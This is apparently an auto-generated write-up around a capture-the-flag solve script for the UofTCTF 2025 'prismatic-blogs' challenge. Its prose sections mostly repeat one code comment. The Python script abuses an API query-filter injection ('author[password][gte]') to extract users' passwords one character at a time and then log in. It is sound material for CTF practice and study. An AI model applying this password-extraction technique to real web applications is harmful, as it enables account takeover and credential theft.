# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-80BF917E33816E89`
> Repository: UofTCTF/uoftctf-2025-chals-public
> Original path: prismatic-blogs/solve/solve.py
> Source: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/prismatic-blogs/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Uoftctf 2025 Chals Public
**Difficulty:** 

## Description

can make this more efficient with binseach

## Concept

can make this more efficient with binseach

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous

## Phases

### analysis: Review the documented script

can make this more efficient with binseach

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
import requests

BASE_URL = "http://localhost:3000"
USERS = ["White", "Bob", "Tommy", "Sam"]
ALPH = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"

def checkPass(user, password):
    res = requests.get(f'{BASE_URL}/api/posts?author[name]={user}&author[password][gte]={password}').json()
    if len(res['posts']) > 0:
        return True
    return False

def login(user, password):
    res = requests.post(f'{BASE_URL}/api/login', json={"name":user, "password":password}).json()
    if res["success"] == True:
        return True, res
    else: return False, None

# can make this more efficient with binseach
def getPosts(user):
    p = ""
    while True:
        found = False
        for ind, i in enumerate(ALPH):
            if not checkPass(user, p + i):
                found = True
                break
        if found:
            p += ALPH[ind-1]
        else:
            p += ALPH[-1]
        if len(p) >= 15 and (res := login(user, p))[0]:
            return res[1]

for user in USERS:
    res = str(getPosts(user))
    if "uoftctf" in res:
        print(res)
        break
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `UofTCTF/uoftctf-2025-chals-public`
- Path: `prismatic-blogs/solve/solve.py`
- Commit: `86cbd20dd46d8548862b448eb1730a1ee998cdb3`
- URL: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/prismatic-blogs/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
